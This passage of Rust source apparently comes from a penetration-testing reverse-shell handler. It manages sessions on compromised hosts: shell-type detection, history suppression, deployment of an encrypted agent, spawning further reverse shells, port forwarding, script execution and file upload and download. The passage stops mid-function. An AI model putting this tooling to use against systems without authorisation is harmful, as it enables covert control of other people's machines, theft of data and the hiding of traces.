//! Session lifecycle, probing, PTY upgrade, command execution and tasks.

use std::collections::{HashMap, VecDeque};
use std::io::Write;
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant};

use mio::Token;

use crate::config::Options;
use crate::core::App;
use crate::log::SessionLog;
use crate::mcp::McpPending;
use crate::pty::agent;
use crate::pty::messenger::{self, Frame, Messenger};
use crate::util::{self, decode_lossy};

/// Maximum bytes buffered for a single shell command capture (32 MiB).
pub const MAX_CAPTURE: usize = 32 * 1024 * 1024;
/// Chunk size for flow-controlled upload streaming (1 MiB).
pub const UPLOAD_STREAM_CHUNK: usize = 1024 * 1024;

/// Plaintext banner sent by the native staged agent before any framing.
pub const NATIVE_BANNER: &[u8] = b"PENAGENT1";

/// Capture bound for download payloads (256 MiB of base64 text).
pub const DOWNLOAD_CAPTURE: usize = 256 * 1024 * 1024;
/// Maximum bytes queued on a session socket before treating it as stuck (32 MiB).
pub const MAX_OUTBUF: usize = 32 * 1024 * 1024;
/// Bytes of recent shell output retained for replay on attach.
pub const LAST_LINES_BYTES: usize = 16 * 1024;

/// Target operating system.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Os {
    /// Unix-like target.
    Unix,
    /// Windows target.
    Windows,
}

impl Os {
    /// Human readable name used in logs and module logic.
    pub fn as_str(&self) -> &'static str {
        match self {
            Os::Unix => "Unix",
            Os::Windows => "Windows",
        }
    }
}

/// Session interaction type.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SessionType {
    /// Raw byte relay.
    Raw,
    /// Line based interaction with local line editing.
    Readline,
    /// PTY via the Python agent (or detected directly).
    Pty,
}

impl SessionType {
    /// Display label.
    pub fn as_str(&self) -> &'static str {
        match self {
            SessionType::Raw => "Raw",
            SessionType::Readline => "Readline",
            SessionType::Pty => "PTY",
        }
    }
}

/// Windows shell subtype.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ShellSubtype {
    /// cmd.exe.
    Cmd,
    /// PowerShell.
    Psh,
}

/// Reasons a session process is booting.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum BootStep {
    /// Suppress target history.
    Histfile,
    /// Discover binaries.
    Binaries,
    /// Gather hostname/system/arch.
    SystemInfo,
    /// Record shell pid.
    ShellPid,
    /// Record user name.
    User,
    /// Record tty.
    Tty,
    /// Record working directory.
    Cwd,
    /// Probe remote python version.
    PythonVersion,
    /// First persistent shell check.
    Persistent1,
    /// Second persistent shell check.
    Persistent2,
    /// Finished.
    Done,
}

/// What a pending shell operation is for.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PendingKindTag {
    Determine,
    DeployAgent,
    Boot(BootStep),
    Task,
}

/// How a pending shell op completes.
enum PendingKind {
    Raw { expect: Expect },
    Marker { start: String, end: String },
}

enum Expect {
    Determine {
        name1: String,
        val1: String,
        name2: String,
        val2: String,
    },
    DeployAgent,
}

/// A shell command waiting for a response.
pub struct PendingShell {
    tag: PendingKindTag,
    kind: PendingKind,
    buffer: Vec<u8>,
    deadline: Instant,
    max_capture: usize,
    truncated: bool,
}

/// Purpose of an agent EXEC job.
#[derive(Debug, Clone)]
pub enum AgentPurpose {
    /// Print output live to stdout.
    Print,
    /// Collect output for the current task.
    Collect,
    /// Stream upload data to stdin.
    Upload,
    /// Stream a binary download into a spool file (no capture limit).
    DownloadStream,
}

/// An in-flight agent stream job.
pub struct AgentJob {
    purpose: AgentPurpose,
    stdout_id: [u8; 2],
    stderr_id: [u8; 2],
    out: Vec<u8>,
    err: Vec<u8>,
    out_closed: bool,
    err_closed: bool,
    deadline: Option<Instant>,
    max_capture: usize,
    truncated: bool,
    /// Download spool (path, file, bytes written).
    spool: Option<(PathBuf, std::fs::File, u64)>,
}

/// One prepared upload item.
#[derive(Debug, Clone)]
pub struct UploadFile {
    /// Name on the target.
    pub filename: String,
    /// Raw bytes to upload.
    pub data: Vec<u8>,
    /// True when the bytes are a gzip tar archive to extract remotely.
    pub is_archive: bool,
}

/// Task queued on a session.
pub enum Task {
    /// Execute a command and print its output.
    ExecPrint(String),
    /// Execute a command and collect output (MCP exec).
    ExecCollect { cmd: String, mcp: McpPending },
    /// Prepare and upload local files / URLs.
    Upload {
        items: Vec<String>,
        remote_dir: Option<String>,
        mcp: Option<McpPending>,
        follow_up: Option<FollowUp>,
    },
    /// Upload already-prepared items.
    UploadPrepared {
        files: Vec<UploadFile>,
        remote_dir: Option<String>,
        mcp: Option<McpPending>,
        follow_up: Option<FollowUp>,
    },
    /// Download remote items into a local folder.
    Download {
        items: Vec<String>,
        dest: Option<String>,
        open_after: bool,
        mcp: Option<McpPending>,
    },
    /// Run a script (already fetched, bytes) on the target.
    Script { content: Vec<u8> },
    /// Spawn an additional reverse shell.
    Spawn {
        port: Option<u16>,
        host: Option<String>,
    },
    /// Force an upgrade of the current shell.
    Upgrade,
    /// Open a local port forward.
    PortFwd {
        lhost: String,
        lport: u16,
        rhost: String,
        rport: u16,
    },
    /// Change the remote working directory.
    ChangeCwd { path: String },
}

enum UploadStage {
    Finalize {
        temp_path: String,
        dest_path: String,
        is_archive: bool,
        remote_dir: String,
    },
    /// Non-agent chunked upload: base64 appended heredoc-style per chunk.
    Chunks {
        temp_path: String,
        dest_path: String,
        is_archive: bool,
        remote_dir: String,
        b64: String,
        offset: usize,
    },
    /// Windows fetch/unpack via the HTTP file server.
    WinFetch {
        server_id: u32,
        temp_files: Vec<PathBuf>,
        destination: String,
        filenames: Vec<String>,
    },
}

/// Action queued to run after an upload batch completes.
pub enum FollowUp {
    /// Invoke ConPtyShell after it has been uploaded (Windows upgrade).
    UpgradeConPty { shell_cmd: bool },
    /// Extract the uploaded standalone Python archive and deploy the agent.
    StandalonePython,
}

/// Flow-controlled upload payload streaming to the agent.
pub struct UploadStream {
    /// Framed TLV bytes not yet queued.
    pub data: Vec<u8>,
    /// Offset into `data` already queued.
    pub pos: usize,
}

/// HTTP file server state for a Windows transfer in flight.
pub struct WinStage {
    /// File server id serving the helper files.
    pub server_id: u32,
    /// Local helper files to remove when done.
    pub temp_files: Vec<PathBuf>,
}

enum TaskRun {
    ExecPrint,
    ExecCollect {
        mcp: McpPending,
    },
    Upload {
        files: Vec<UploadFile>,
        remote_dir: String,
        index: usize,
        stage: UploadStage,
        mcp: Option<McpPending>,
        uploaded: Vec<String>,
        follow_up: Option<FollowUp>,
        /// Pending framed upload payload (flow-controlled streaming).
        stream: Option<UploadStream>,
    },
    Download {
        items: Vec<String>,
        dest: PathBuf,
        open_after: bool,
        mcp: Option<McpPending>,
        win: Option<WinStage>,
    },
    Script,
    Spawn,
    ChangeCwd {
        path: String,
    },
    /// Standalone Python deployment: None = detect libc, Some = extract archive.
    Standalone {
        dest: Option<String>,
    },
}

/// A remote shell session.
pub struct Session {
    /// Numeric session id.
    pub id: u32,
    /// Event loop token.
    pub token: Token,
    /// Non-blocking socket.
    pub socket: crate::net::tls::Transport,
    /// Peer IP.
    pub peer_ip: String,
    /// Peer port.
    pub peer_port: u16,
    /// Local address the peer connected to.
    pub local_host: String,
    /// Local port the peer connected to.
    pub local_port: u16,
    /// Listener id for reverse sessions.
    pub listener_id: Option<u32>,
    /// "reverse" or "bind".
    pub source: &'static str,
    /// Target OS once detected.
    pub os: Option<Os>,
    /// Shell interaction type.
    pub session_type: SessionType,
    /// Windows shell subtype.
    pub subtype: Option<ShellSubtype>,
    /// Whether the shell is interactive.
    pub interactive: bool,
    /// Whether the shell echoes input.
    pub echoing: bool,
    /// Whether a PTY is ready.
    pub pty_ready: bool,
    /// Detected prompt bytes.
    pub prompt: Vec<u8>,
    /// Host name.
    pub hostname: String,
    /// OS name (Linux/Darwin/...).
    pub system: String,
    /// Architecture.
    pub arch: String,
    /// Target user.
    pub user: String,
    /// Shell process id.
    pub shell_pid: Option<String>,
    /// Target tty.
    pub tty: Option<String>,
    /// Cached target working directory.
    pub cwd_cache: Option<String>,
    /// Display name.
    pub name: String,
    /// Per-session local directory.
    pub directory: PathBuf,
    /// Session log.
    pub log: SessionLog,
    /// Recent output bytes for replay.
    pub last_lines: VecDeque<u8>,
    /// Bytes received from socket.
    pub bytes_received: u64,
    /// Bytes sent to socket.
    pub bytes_sent: u64,
    /// Smoothed TCP RTT in milliseconds (None until sampled).
    pub rtt_ms: Option<f64>,
    /// Smoothed TCP jitter (rttvar) in milliseconds (None until sampled).
    pub jitter_ms: Option<f64>,
    /// Signal quality level: -1 unknown, 1 (worst) .. 4 (best).
    pub signal: i8,
    /// Last TCP retransmit counter, for loss detection.
    pub last_retrans: Option<u32>,
    /// Pending writes.
    pub outbuf: VecDeque<u8>,
    /// Whether WRITABLE interest is currently registered.
    pub write_interest: bool,
    /// TLV decoder.
    pub messenger: Messenger,
    /// True once the Python agent is deployed.
    pub agent: bool,
    /// Port forwarding tunnels: agent stdin stream id -> local conn id.
    /// Port forwarding tunnels: agent stream id -> (local conn id, is stderr
    /// side, tunnel stdin id for EOF frames).
    pub portfwd_streams: HashMap<u16, (u64, bool, [u8; 2])>,
    /// Cipher for encrypted agent frames (set when deployed with -K).
    pub cipher: Option<crate::crypto::KeySet>,
    /// Streaming decoder for encrypted frames from the wire.
    pub frame_decoder: crate::crypto::FrameDecoder,
    /// Cipher prepared at deploy time; activated on successful deployment.
    pending_cipher: Option<crate::crypto::KeySet>,
    /// Active pending shell op.
    pending: Option<PendingShell>,
    /// Active agent job.
    agent_job: Option<AgentJob>,
    /// Stream id counter for agent exec.
    stream_next: u16,
    /// Queued tasks.
    pub tasks: VecDeque<Task>,
    /// Currently running task.
    current_task: Option<TaskRun>,
    /// Boot steps remaining.
    boot_steps: VecDeque<BootStep>,
    /// Boot data.
    bins: HashMap<String, Option<String>>,
    has_persistent_shell: Option<bool>,
    persistent_pid: Option<String>,
    python_version: Option<(u32, u32, u32)>,
    python_bin: Option<String>,
    /// True when a freshly connected session has not been upgraded yet.
    pub is_new: bool,
    /// Set by finish_boot; `App::put_session` fires `on_session_ready` after
    /// the session is back in the map (it is taken while booting).
    pub pending_ready: bool,
    /// The peer is the native staged agent (banner handshake in progress/done).
    pub native_agent: bool,
    /// Partial native banner bytes held until the full banner arrives.
    native_prefix: Vec<u8>,
    /// Standalone Python binary deployed on the target (if any).
    pub standalone_python: Option<String>,
    /// Detected target libc flavor (Linux): "glibc" or "musl".
    pub libc: Option<String>,
    /// Standalone Python upgrade already attempted.
    pub upgrade_standalone_attempted: bool,
    /// Upgrade attempted flag.
    pub upgrade_attempted: bool,
    /// Uploaded remote paths (for cleanup module).
    pub uploaded_paths: Vec<String>,
    /// Closed flag.
    pub closed: bool,
    /// Whether this session is waiting for initial boot to finish.
    pub booting: bool,
    /// True while a worker is preparing upload files for this session.
    pub preparing_upload: bool,
    /// Whether first-attach module hooks already ran.
    pub first_attach_done: bool,
}

impl Session {
    /// Create a session around an accepted socket.
    #[allow(clippy::too_many_arguments)]
    pub fn new(
        id: u32,
        token: Token,
        socket: crate::net::tls::Transport,
        peer_ip: String,
        peer_port: u16,
        local_host: String,
        local_port: u16,
        listener_id: Option<u32>,
        source: &'static str,
        options: &Options,
    ) -> Self {
        let directory = options
            .basedir
            .join("sessions")
            .join(format!("pending-{id}"));
        Session {
            id,
            token,
            socket,
            peer_ip,
            peer_port,
            local_host,
            local_port,
            listener_id,
            source,
            os: None,
            session_type: SessionType::Raw,
            subtype: None,
            interactive: false,
            echoing: false,
            pty_ready: false,
            prompt: Vec::new(),
            hostname: String::new(),
            system: String::new(),
            arch: String::new(),
            user: String::new(),
            shell_pid: None,
            tty: None,
            cwd_cache: None,
            name: String::new(),
            directory,
            log: SessionLog::buffered(options),
            last_lines: VecDeque::new(),
            bytes_received: 0,
            bytes_sent: 0,
            rtt_ms: None,
            jitter_ms: None,
            signal: -1,
            last_retrans: None,
            outbuf: VecDeque::new(),
            write_interest: false,
            messenger: Messenger::new(),
            agent: false,
            portfwd_streams: HashMap::new(),
            cipher: None,
            pending_cipher: None,
            frame_decoder: crate::crypto::FrameDecoder::default(),
            pending: None,
            agent_job: None,
            stream_next: 1,
            tasks: VecDeque::new(),
            current_task: None,
            boot_steps: VecDeque::new(),
            bins: HashMap::new(),
            has_persistent_shell: None,
            persistent_pid: None,
            python_version: None,
            python_bin: None,
            is_new: true,
            pending_ready: false,
            native_agent: false,
            native_prefix: Vec::new(),
            upgrade_attempted: false,
            standalone_python: None,
            libc: None,
            upgrade_standalone_attempted: false,
            uploaded_paths: Vec::new(),
            closed: false,
            booting: true,
            preparing_upload: false,
            first_attach_done: false,
        }
    }

    /// Whether the session is ready for user interaction.
    /// Sample kernel TCP metrics (Linux TCP_INFO): (rtt_ms, jitter_ms, retransmits).
    #[cfg(target_os = "linux")]
    pub fn tcp_signal(&self) -> Option<(f64, f64, u32)> {
        let fd = self.socket.as_raw_fd();
        let mut info: nix::libc::tcp_info = unsafe { std::mem::zeroed() };
        let mut len = std::mem::size_of::<nix::libc::tcp_info>() as u32;
        let rc = unsafe {
            nix::libc::getsockopt(
                fd,
                nix::libc::IPPROTO_TCP,
                nix::libc::TCP_INFO,
                &mut info as *mut _ as *mut nix::libc::c_void,
                &mut len,
            )
        };
        if rc != 0 || len < 104 {
            return None;
        }
        Some((
            info.tcpi_rtt as f64 / 1000.0,
            info.tcpi_rttvar as f64 / 1000.0,
            info.tcpi_retrans,
        ))
    }

    /// Non-Linux hosts have no portable TCP_INFO sample here.
    #[cfg(not(target_os = "linux"))]
    pub fn tcp_signal(&self) -> Option<(f64, f64, u32)> {
        None
    }

    pub fn ready(&self) -> bool {
        !self.booting && !self.closed
    }

    /// Display label for tables.
    pub fn type_label(&self) -> &'static str {
        self.session_type.as_str()
    }

    /// Start the OS/shell determination probe.
    pub fn begin(&mut self, app: &mut App) {
        let name1 = util::rand_alpha(4).unwrap_or_else(|_| "aaaa".to_string());
        let val1 = util::rand_alpha(4).unwrap_or_else(|_| "bbbb".to_string());
        let name2 = util::rand_alpha(4).unwrap_or_else(|_| "cccc".to_string());
        let val2 = util::rand_alpha(4).unwrap_or_else(|_| "dddd".to_string());
        let cmd = format!(" {name1}={val1} {name2}={val2}; echo ${name1}${name2}\n");
        self.send_bytes(&cmd.into_bytes());
        let now = Instant::now();
        self.pending = Some(PendingShell {
            tag: PendingKindTag::Determine,
            kind: PendingKind::Raw {
                expect: Expect::Determine {
                    name1,
                    val1,
                    name2,
                    val2,
                },
            },
            buffer: Vec::new(),
            deadline: now + Duration::from_secs(app.options.timeout_short.max(1)),
            max_capture: 65_536,
            truncated: false,
        });
    }

    /// Enqueue a task for this session.
    pub fn push_task(&mut self, task: Task) {
        self.tasks.push_back(task);
    }

    /// Queue an exec-print task.
    pub fn push_exec_print(&mut self, cmd: &str) {
        self.tasks.push_back(Task::ExecPrint(cmd.to_string()));
    }

    /// Queue an upload of local items/URLs.
    pub fn push_upload(&mut self, items: Vec<String>, remote_dir: Option<String>) {
        self.tasks.push_back(Task::Upload {
            items,
            remote_dir,
            mcp: None,
            follow_up: None,
        });
    }

    /// Queue a download.
    pub fn push_download(&mut self, items: Vec<String>, dest: Option<String>, open_after: bool) {
        self.tasks.push_back(Task::Download {
            items,
            dest,
            open_after,
            mcp: None,
        });
    }

    /// Queue script execution.
    pub fn push_script(&mut self, content: Vec<u8>) {
        self.tasks.push_back(Task::Script { content });
    }

    /// Queue spawning a new shell.
    pub fn push_spawn(&mut self, port: Option<u16>, host: Option<String>) {
        self.tasks.push_back(Task::Spawn { port, host });
    }

    // ---------------------------------------------------------------------
    // Socket I/O
    // ---------------------------------------------------------------------

    /// Encrypt one frame when the cipher is active (for batched payloads).
    fn wrap_frame(&self, frame: &[u8]) -> Vec<u8> {
        if let Some(keys) = self.cipher.as_ref() {
            let mode = self.frame_decoder.mode.unwrap_or(crate::crypto::Mode::Aead);
            keys.cipher(mode).encrypt_frame(frame)
        } else {
            frame.to_vec()
        }
    }

    /// Send one TLV frame, encrypting when the agent cipher is active.
    pub fn send_tlv_frame(&mut self, frame: &[u8]) {
        if let Some(keys) = self.cipher.as_ref() {
            let mode = self.frame_decoder.mode.unwrap_or(crate::crypto::Mode::Aead);
            self.send_bytes(&keys.cipher(mode).encrypt_frame(frame));
        } else {
            self.send_bytes(frame);
        }
    }

    /// Queue bytes for sending, writing directly when possible.
    pub fn send_bytes(&mut self, data: &[u8]) {
        if data.is_empty() || self.closed {
            return;
        }
        if self.outbuf.is_empty() {
            match self.socket.write(data) {
                Ok(n) if n == data.len() => {
                    self.bytes_sent += n as u64;
                    return;
                }
                Ok(n) => {
                    self.bytes_sent += n as u64;
                    self.outbuf.extend(&data[n..]);
                }
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                    self.outbuf.extend(data);
                }
                Err(_) => {
                    self.closed = true;
                    return;
                }
            }
        } else {
            self.outbuf.extend(data);
        }
        if self.outbuf.len() > MAX_OUTBUF {
            self.closed = true;
        }
    }

    /// Flush pending writes; returns true when the buffer is empty.
    pub fn flush_outbuf(&mut self) -> bool {
        while !self.outbuf.is_empty() {
            let (front, _) = self.outbuf.as_slices();
            match self.socket.write(front) {
                Ok(0) => {
                    self.closed = true;
                    return false;
                }
                Ok(n) => {
                    self.outbuf.drain(..n);
                    self.bytes_sent += n as u64;
                }
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => return false,
                Err(_) => {
                    self.closed = true;
                    return false;
                }
            }
        }
        true
    }

    /// Called by the event loop when the socket is readable.
    pub fn on_readable(&mut self, app: &mut App) {
        let mut buf = vec![0u8; app.options.network_buffer_size.max(1024)];
        loop {
            match self.socket.read(&mut buf) {
                Ok(0) => {
                    self.closed = true;
                    break;
                }
                Ok(n) => {
                    self.bytes_received += n as u64;
                    let data = buf[..n].to_vec();
                    self.process_incoming(app, &data);
                    if self.closed {
                        break;
                    }
                }
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => break,
                Err(_) => {
                    self.closed = true;
                    break;
                }
            }
        }
    }

    /// Adopt a native staged agent: it sends the plaintext banner, then TLV
    /// frames (encrypted when deployed with a passphrase). Boot probes are
    /// skipped entirely.
    fn adopt_native_agent(&mut self, app: &mut App, rest: &[u8]) {
        self.native_agent = true;
        self.native_prefix.clear();
        self.pending = None;
        self.boot_steps.clear();
        self.agent = true;
        self.cipher = self.pending_cipher.take();
        self.session_type = SessionType::Pty;
        self.interactive = true;
        self.echoing = true;
        self.pty_ready = true;
        self.python_bin = None;
        self.prompt = Vec::new();
        self.messenger.reset();
        let data: Vec<u8> = match self.cipher.clone() {
            Some(keys) => self.frame_decoder.feed(&keys, rest).concat(),
            None => rest.to_vec(),
        };
        if let Ok(frames) = self.messenger.feed(&data) {
            for frame in frames {
                if frame.kind == messenger::SHELL && !frame.data.is_empty() {
                    self.prompt = frame.data;
                }
            }
        }
        if self.prompt.is_empty() {
            self.prompt = b"agent".to_vec();
        }
        self.finish_boot(app, true);
    }

    fn process_incoming(&mut self, app: &mut App, data: &[u8]) {
        if self.agent {
            // Decrypt framed records first when the cipher is active.
            let data: Vec<u8> = match self.cipher.clone() {
                Some(keys) => self.frame_decoder.feed(&keys, data).concat(),
                None => data.to_vec(),
            };
            match self.messenger.feed(&data) {
                Ok(frames) => {
                    for frame in frames {
                        self.handle_frame(app, frame);
                        if self.closed {
                            break;
                        }
                    }
                }
                Err(e) => {
                    app.logger.error(&format!("Session {}: {}", self.id, e));
                    self.closed = true;
                }
            }
            return;
        }
        if self.pending.is_some() && !self.native_agent {
            // Native staged agent detection on the first plaintext bytes.
            let is_empty = self
                .pending
                .as_ref()
                .map(|p| p.buffer.is_empty())
                .unwrap_or(false);
            if is_empty && self.native_prefix.is_empty() {
                if data.starts_with(NATIVE_BANNER) {
                    return self.adopt_native_agent(app, &data[NATIVE_BANNER.len()..]);
                }
                if data.len() < NATIVE_BANNER.len() && NATIVE_BANNER.starts_with(data) {
                    self.native_prefix = data.to_vec();
                    return;
                }
            } else if !self.native_prefix.is_empty() {
                let mut combined = std::mem::take(&mut self.native_prefix);
                combined.extend_from_slice(data);
                if combined.starts_with(NATIVE_BANNER) {
                    return self.adopt_native_agent(app, &combined[NATIVE_BANNER.len()..]);
                }
                // Not a native agent after all; treat as a normal shell.
                if let Some(pending) = self.pending.as_mut() {
                    pending.buffer.extend_from_slice(&combined);
                }
                self.check_pending(app);
                return;
            }
        }
        if self.pending.is_some() {
            // With -K the agent encrypts from its very first frame; decrypt
            // through the deploy decoder (negotiates the mode) before the
            // plaintext TLV scan.
            let data: Vec<u8> = match self.pending_cipher.clone() {
                Some(keys) => self.frame_decoder.feed(&keys, data).concat(),
                None => data.to_vec(),
            };
            if let Some(pending) = self.pending.as_mut() {
                if pending.buffer.len() + data.len() > pending.max_capture {
                    pending.truncated = true;
                    let take = pending.max_capture.saturating_sub(pending.buffer.len());
                    pending
                        .buffer
                        .extend_from_slice(&data[..take.min(data.len())]);
                } else {
                    pending.buffer.extend_from_slice(&data);
                }
            }
            self.check_pending(app);
            return;
        }
        self.route_shell_output(app, data);
    }

    fn handle_frame(&mut self, app: &mut App, frame: Frame) {
        match frame.kind {
            messenger::SHELL => {
                if frame.data.is_empty() {
                    self.closed = true;
                    return;
                }
                if self.pending.is_some() {
                    // Pre-agent trap detection during deployment.
                    if let Some(pending) = self.pending.as_mut() {
                        if pending.buffer.len() + frame.data.len() <= pending.max_capture {
                            pending.buffer.extend_from_slice(&frame.data);
                        }
                    }
                    return;
                }
                self.route_shell_output(app, &frame.data);
            }
            messenger::RESIZE => {}
            messenger::STREAM => {
                if frame.data.len() < messenger::STREAM_BYTES {
                    return;
                }
                let mut id = [0u8; 2];
                id.copy_from_slice(&frame.data[..2]);
                let payload = &frame.data[2..];
                // Port forwarding tunnels are routed by stream id. EOF on
                // stdout closes the local client; EOF on stderr only drops
                // the error side.
                let stream_num = u16::from_be_bytes(id);
                if let Some((conn_id, is_err, stdin_id)) =
                    self.portfwd_streams.get(&stream_num).copied()
                {
                    if payload.is_empty() {
                        // P4: stderr EOF is normal half-shutdown of the relay
                        // error side - drop only that entry; stdout continues.
                        if is_err {
                            self.portfwd_streams.remove(&stream_num);
                        } else {
                            // stdout EOF: the tunnel is done. This session is
                            // currently TAKEN out of the map during dispatch,
                            // so cleanup + the stdin EOF frame run here on
                            // `self` (N3), and close_portfwd_conn (invoked via
                            // portfwd_remote_eof) must NOT send EOF again.
                            self.portfwd_streams
                                .retain(|_, (cid, _, _)| *cid != conn_id);
                            if let Ok(frame) = messenger::stream_frame(stdin_id, &[]) {
                                self.send_tlv_frame(&frame);
                            }
                            // Half-close: mark remote EOF; the conn closes
                            // once its outbuf drains (App helper decides).
                            app.portfwd_remote_eof(conn_id);
                        }
                    } else if is_err {
                        // Relay errors go to the operator log, not the tunnel.
                        let text = String::from_utf8_lossy(payload);
                        for line in text.lines().take(4) {
                            if !line.trim().is_empty() {
                                app.logger.warn(&format!("<REMOTE> portfwd: {line}"));
                            }
                        }
                    } else {
                        app.portfwd_conn_data(conn_id, payload);
                    }
                    return;
                }
                let mut completed = false;
                if let Some(job) = self.agent_job.as_mut() {
                    if id == job.stdout_id || id == job.stderr_id {
                        let is_stdout = id == job.stdout_id;
                        if payload.is_empty() {
                            if is_stdout {
                                job.out_closed = true;
                            } else {
                                job.err_closed = true;
                            }
                        } else {
                            match job.purpose {
                                AgentPurpose::Print => {
                                    let mut out = std::io::stdout();
                                    let _ = out.write_all(payload);
                                    let _ = out.flush();
                                }
                                AgentPurpose::DownloadStream => {
                                    // Spool to disk; stderr is captured.
                                    if is_stdout {
                                        if job.spool.is_none() {
                                            // Spool file is opened lazily in
                                            // start_download_stream.
                                        }
                                        if let Some((_, file, total)) = job.spool.as_mut() {
                                            if file.write_all(payload).is_ok() {
                                                *total += payload.len() as u64;
                                            }
                                        }
                                    } else {
                                        if job.err.len() + payload.len() > job.max_capture {
                                            job.truncated = true;
                                            let take = job.max_capture
                                                - job.err.len().min(job.max_capture);
                                            job.err.extend_from_slice(
                                                &payload[..take.min(payload.len())],
                                            );
                                        } else {
                                            job.err.extend_from_slice(payload);
                                        }
                                    }
                                }
                                _ => {
                                    if job.out.len() + job.err.len() + payload.len()
                                        > job.max_capture
                                    {
                                        job.truncated = true;
                                    } else if is_stdout {
                                        job.out.extend_from_slice(payload);
                                    } else {
                                        job.err.extend_from_slice(payload);
                                    }
                                }
                            }
                        }
                        completed = job.out_closed && job.err_closed;
                    }
                }
                if completed {
                    self.finish_agent_job(app, None);
                }
            }
            _ => {}
        }
    }

    fn route_shell_output(&mut self, app: &mut App, data: &[u8]) {
        for &b in data {
            if self.last_lines.len() >= LAST_LINES_BYTES {
                self.last_lines.pop_front();
            }
            self.last_lines.push_back(b);
        }
        self.log.record(data, false);
        if app.attached == Some(self.id) {
            app.write_attached_raw(data);
        }
    }

    fn check_pending(&mut self, app: &mut App) {
        let Some(pending) = self.pending.as_ref() else {
            return;
        };
        match &pending.kind {
            PendingKind::Raw { expect } => match expect {
                Expect::Determine { .. } => {
                    if self.determine_ready(&pending.buffer) {
                        self.finish_determine(app);
                    }
                }
                Expect::DeployAgent => {
                    if self.try_finish_deploy(app) {
                        // handled inside
                    }
                }
            },
            PendingKind::Marker { start, end } => {
                if let Some(result) = extract_between(&pending.buffer, start, end) {
                    let text = decode_lossy(&result).trim().to_string();
                    self.complete_pending(app, PendingOutcome::Text(text));
                }
            }
        }
    }

    fn complete_pending(&mut self, app: &mut App, outcome: PendingOutcome) {
        let Some(pending) = self.pending.take() else {
            return;
        };
        if pending.truncated {
            app.logger
                .warn(&format!("Session {}: command output truncated", self.id));
        }
        match pending.tag {
            PendingKindTag::Determine => {}
            PendingKindTag::DeployAgent => {}
            PendingKindTag::Boot(step) => self.handle_boot_result(app, step, outcome),
            PendingKindTag::Task => self.handle_task_result(app, outcome),
        }
    }

    // ---------------------------------------------------------------------
    // Determination and boot
    // ---------------------------------------------------------------------

    fn determine_ready(&self, buffer: &[u8]) -> bool {
        let Some(pending) = self.pending.as_ref() else {
            return false;
        };
        let PendingKind::Raw {
            expect:
                Expect::Determine {
                    name1,
                    val1,
                    name2: _,
                    val2,
                },
        } = &pending.kind
        else {
            return false;
        };
        let data = decode_lossy(buffer);
        if data.contains(&format!("{val1}{val2}")) {
            return true;
        }
        if data.contains(&format!(
            "'{name1}' is not recognized as an internal or external command"
        )) {
            return data.contains("batch file.\r\n");
        }
        if let Ok(re) = regex::Regex::new(r"PS[^\r\n]*>") {
            if re.is_match(&data) {
                return true;
            }
        }
        if data.contains(&format!(
            "The term '{name1}={val1}' is not recognized as the name of a cmdlet"
        )) {
            if let Ok(re) = regex::Regex::new(r"or operable[^\r\n]*>") {
                return re.is_match(&data);
            }
        }
        if let Ok(re) = regex::Regex::new(r"Microsoft Windows[^\r\n]*>") {
            if re.is_match(&data) {
                return true;
            }
        }
        if let Ok(re) = regex::Regex::new(r"[A-Za-z]:\\[^\r\n]*>\s*$") {
            if re.is_match(&data) {
                // Exclude PowerShell prompts.
                let last_line = data.lines().last().unwrap_or("");
                if !last_line.trim_start().starts_with("PS ") {
                    return true;
                }
            }
        }
        false
    }

    fn finish_determine(&mut self, app: &mut App) {
        let Some(pending) = self.pending.take() else {
            return;
        };
        let (name1, val1, name2, val2) = match &pending.kind {
            PendingKind::Raw {
                expect:
                    Expect::Determine {
                        name1,
                        val1,
                        name2,
                        val2,
                    },
            } => (name1.clone(), val1.clone(), name2.clone(), val2.clone()),
            _ => return,
        };
        let response = decode_lossy(&pending.buffer);
        let marker = format!("{val1}{val2}");
        if response.contains(&marker) {
            self.os = Some(Os::Unix);
            self.echoing = response.contains(&format!("echo ${name1}${name2}"));
            let echoed_cmd = format!(" {name1}={val1} {name2}={val2}; echo ${name1}${name2}");
            let head = if self.echoing && response.contains(&echoed_cmd) {
                response
                    .split_once(&echoed_cmd)
                    .map(|(h, _)| h)
                    .unwrap_or("")
            } else {
                response.split_once(&marker).map(|(h, _)| h).unwrap_or("")
            };
            self.interactive = !head.trim().is_empty();
            self.prompt = if self.interactive {
                head.lines().last().unwrap_or("").as_bytes().to_vec()
            } else {
                Vec::new()
            };
            if !app.options.keep_history {
                self.boot_steps.push_back(BootStep::Histfile);
            }
            self.boot_steps.push_back(BootStep::Binaries);
            self.boot_steps.push_back(BootStep::SystemInfo);
            self.boot_steps.push_back(BootStep::ShellPid);
            self.boot_steps.push_back(BootStep::User);
            self.boot_steps.push_back(BootStep::Tty);
            self.boot_steps.push_back(BootStep::Cwd);
            self.boot_steps.push_back(BootStep::Persistent1);
            self.boot_steps.push_back(BootStep::Persistent2);
        } else if response.contains(&format!(
            "The term '{name1}={val1}' is not recognized as the name of a cmdlet"
        )) || regex::Regex::new(r"PS[^\r\n]*>")
            .map(|re| re.is_match(&response))
            .unwrap_or(false)
        {
            self.os = Some(Os::Windows);
            self.session_type = SessionType::Raw;
            self.subtype = Some(ShellSubtype::Psh);
            self.interactive = true;
            self.echoing = false;
            self.prompt = response.lines().last().unwrap_or("").as_bytes().to_vec();
            self.boot_steps.push_back(BootStep::SystemInfo);
            self.boot_steps.push_back(BootStep::User);
            self.boot_steps.push_back(BootStep::Cwd);
        } else if response.contains(&format!(
            "'{name1}' is not recognized as an internal or external command"
        )) || regex::Regex::new("Microsoft Windows[^\r\n]*>")
            .map(|re| re.is_match(&response))
            .unwrap_or(false)
        {
            self.os = Some(Os::Windows);
            self.session_type = SessionType::Raw;
            self.subtype = Some(ShellSubtype::Cmd);
            self.interactive = true;
            self.echoing = true;
            self.prompt = response.lines().last().unwrap_or("").as_bytes().to_vec();
            self.boot_steps.push_back(BootStep::SystemInfo);
            self.boot_steps.push_back(BootStep::User);
            self.boot_steps.push_back(BootStep::Cwd);
        } else {
            self.closed = true;
            return;
        }
